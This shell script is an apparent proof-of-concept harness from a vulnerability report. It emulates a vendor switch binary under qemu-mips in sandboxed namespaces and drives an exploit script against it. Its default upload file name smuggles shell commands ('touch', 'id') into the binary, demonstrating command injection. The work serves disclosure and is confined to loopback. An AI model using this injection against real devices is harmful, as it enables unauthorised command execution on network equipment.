#!/bin/sh
# MFUU user-mode emulation driver (qemu-mips, vendor rootfs as -L prefix).
#   unshare -rn --fork --pid sh poc/emu_user_mode.sh <password> <stage> [TFTP file name]
# * user namespace    -> uid 0 inside (on the device inittab respawns /bin/mfuu as root)
# * network namespace -> only loopback exists, nothing outside is contacted
# * PID namespace     -> every emulated process is gone when this script exits
# qemu-user maps only files that already exist under -L into the rootfs (new paths fall through to the
# host), so the upload target is pre-created and the injected commands use slash-less relative names; the
# guest working directory is the scratch rootfs' /tmp, so every write stays inside the scratch directory.
SCRIPT_DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
REPORT_DIR=$(CDPATH= cd -- "$SCRIPT_DIR/.." && pwd)
W=${WORK_DIR:-$REPORT_DIR/_work}
R=$W/rootfs
if [ ! -x "$R/bin/mfuu" ]; then
  echo "ERROR: missing extracted vendor rootfs at $R (unpack initramfs + qshs into $R first)" >&2
  exit 1
fi
if [ ! -f "$R/lib/mfuu_emu_shim.so" ]; then
  clang --target=mips-linux-gnu -mabi=32 -EB -fPIC -shared -O2 -nostdlib \
    -o "$R/lib/mfuu_emu_shim.so" "$SCRIPT_DIR/mfuu_emu_shim.c" || {
    echo "ERROR: missing $R/lib/mfuu_emu_shim.so and auto-build failed" >&2; exit 1; }
fi
mkdir -p "$W/emu"
PW=${1:-admin}; STAGE=${2:-upload}
FN=${3:-poc.all;touch mfuu_pwned;id > mfuu_id;false}
E=$W/emu
mkdir -p "$R/data/switch/files" "$R/data/switch/tmp"
: > "$R/data/switch/files/$FN"
: > $R/tmp/mfuu_id; : > $R/tmp/mfuu_pwned; : > $R/tmp/fw_upgrade.lock
ip link set lo up
cd $R/tmp || exit 1
rm -f $E/mfuu_strace.log $E/poc.log $E/mfuu_stdout.log
# stdout on a pty (line buffered) so that puts() messages of the vendor binary are flushed
script -q -c "bwrap --unshare-pid --dev-bind / / qemu-mips -strace -E LD_PRELOAD=/lib/mfuu_emu_shim.so -L $R $R/bin/mfuu 2> $E/mfuu_strace.log" /dev/null > $E/mfuu_stdout.log 2>&1 &
PID=$!
sleep 2
python3 "$SCRIPT_DIR/mfuu_poc.py" --host 127.0.0.1 --password "$PW" --stage "$STAGE" --filename "$FN" > $E/poc.log 2>&1
echo "poc_exit=$?" >> $E/poc.log
sleep 4
kill $PID 2>/dev/null
sleep 1
echo "=== result files in guest /tmp:" >> $E/poc.log
ls -la $R/tmp/ >> $E/poc.log 2>&1
[ -s $R/tmp/mfuu_id ] && { echo "=== /tmp/mfuu_id:" >> $E/poc.log; cat $R/tmp/mfuu_id >> $E/poc.log; }
echo "=== uploaded file (path as resolved by the kernel):" >> $E/poc.log
ls -la "$R/data/switch/files/$FN" >> $E/poc.log 2>&1
cat "$R/data/switch/files/$FN" >> $E/poc.log 2>&1; echo >> $E/poc.log
